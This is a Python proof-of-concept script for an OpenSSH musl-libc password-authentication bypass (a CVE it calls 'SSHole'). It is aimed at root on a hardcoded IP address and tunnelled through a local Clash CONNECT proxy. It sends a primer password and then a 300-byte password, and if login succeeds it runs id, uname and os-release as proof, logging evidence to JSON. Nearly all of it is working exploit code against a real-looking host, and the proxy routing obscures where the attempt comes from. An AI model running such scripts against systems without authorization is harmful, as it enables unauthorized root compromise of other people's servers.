#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase13: safe reproduction attempt of CVE-2026-123158 ("SSHole", OpenSSH musl-libc
password auth bypass, CVSS 8.1, CISA KEV) against target root, via Clash CONNECT tunnel.
Expected: FAIL on Debian glibc build (bug is musl-only). One primer + one 300-byte password.
No proxy env / no direct connection: the whole SSH session rides inside the Clash tunnel."""
import json, os, socket, sys, time
HERE = os.path.dirname(os.path.abspath(__file__))
HOST, PORT, PROXY = "206.187.201.175", 22, ("127.0.0.1", 7897)
OUT = os.path.join(HERE, "evidence", "p13_ssh_poc.json")
rec = {"target": "%s:%d" % (HOST, PORT), "proxy": "CONNECT 127.0.0.1:7897", "poc": "CVE-2026-123158 / SSHole", "steps": []}


def tunnel():
    s = socket.create_connection(PROXY, timeout=12)
    s.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n" % (HOST, PORT, HOST, PORT)).encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        c = s.recv(4096)
        if not c:
            break
        buf += c
    first = buf.split(b"\r\n", 1)[0].decode("latin1")
    rec["steps"].append({"step": "connect_tunnel", "status": first})
    if "200" not in first:
        raise RuntimeError("proxy CONNECT failed: " + first)
    return s


def main():
    try:
        import paramiko
    except Exception as e:
        rec["error"] = "paramiko missing: %r" % (e,)
        json.dump(rec, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
        print(rec); return
    s = tunnel()
    t = paramiko.Transport(s)
    t.start_client(timeout=15)
    rec["remote_banner"] = t.remote_version
    rec["libc_inference"] = "Debian-5+deb11u7 build -> glibc (bug requires musl)" if "Debian" in t.remote_version else "unknown"
    print("banner:", t.remote_version, flush=True)
    # 0) auth_none: list allowed methods (standard, non-intrusive)
    try:
        t.auth_none("root")
        rec["auth_none_root"] = {"accepted": True}
        rec["steps"].append({"step": "auth_none", "accepted": True})
    except paramiko.BadAuthenticationType as e:
        rec["auth_none_root"] = {"accepted": False, "allowed_types": list(e.allowed_types)}
        rec["steps"].append({"step": "auth_none", "accepted": False, "allowed_types": list(e.allowed_types)})
    except Exception as e:
        rec["auth_none_root"] = {"accepted": False, "error": "%s: %s" % (type(e).__name__, str(e)[:160])}
        rec["steps"].append({"step": "auth_none", "error": rec["auth_none_root"]["error"]})
    print("auth_none:", rec["auth_none_root"], flush=True)

    # 1) primer short wrong password (SSHole PoC warms pick_salt in same connection)
    # 2) 300-byte password: musl crypt() -> "*" matches "*" shadow entry; glibc -> mismatch
    for tag, pw in (("primer_short", "x" * 8), ("overflow_300", "A" * 300)):
        try:
            ok = t.auth_password("root", pw)
            r = {"accepted": bool(ok)}
        except paramiko.AuthenticationException as e:
            r = {"accepted": False, "error": "%s: %s" % (type(e).__name__, str(e)[:160])}
        except paramiko.SSHException as e:
            r = {"accepted": False, "error": "SSHException: %s" % (str(e)[:160],)}
        except Exception as e:
            r = {"accepted": False, "error": "%s: %s" % (type(e).__name__, str(e)[:160])}
        rec.setdefault("password_attempts", []).append({"tag": tag, "user": "root", "pw_len": len(pw), **r})
        print(tag, r, flush=True)
        time.sleep(0.8)
        if r.get("accepted"):
            break
    # 3) if by any chance root auth succeeded: run id (proof only, no changes)
    if any(a.get("accepted") for a in rec.get("password_attempts", [])):
        try:
            ch = t.open_session(timeout=10); ch.exec_command("id; uname -a; cat /etc/os-release | head -2")
            rec["post_auth_exec"] = ch.makefile("rb").read().decode("utf-8", "replace")[:500]
        except Exception as e:
            rec["post_auth_exec_error"] = "%s: %s" % (type(e).__name__, str(e)[:160])
    try:
        t.close()
    except Exception:
        pass
    rec["verdict"] = "AUTH_ACCEPTED" if any(a.get("accepted") for a in rec.get("password_attempts", [])) else "AUTH_REJECTED (expected on glibc/patched OpenSSH)"
    json.dump(rec, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    print("verdict:", rec["verdict"], flush=True)


if __name__ == "__main__":
    main()
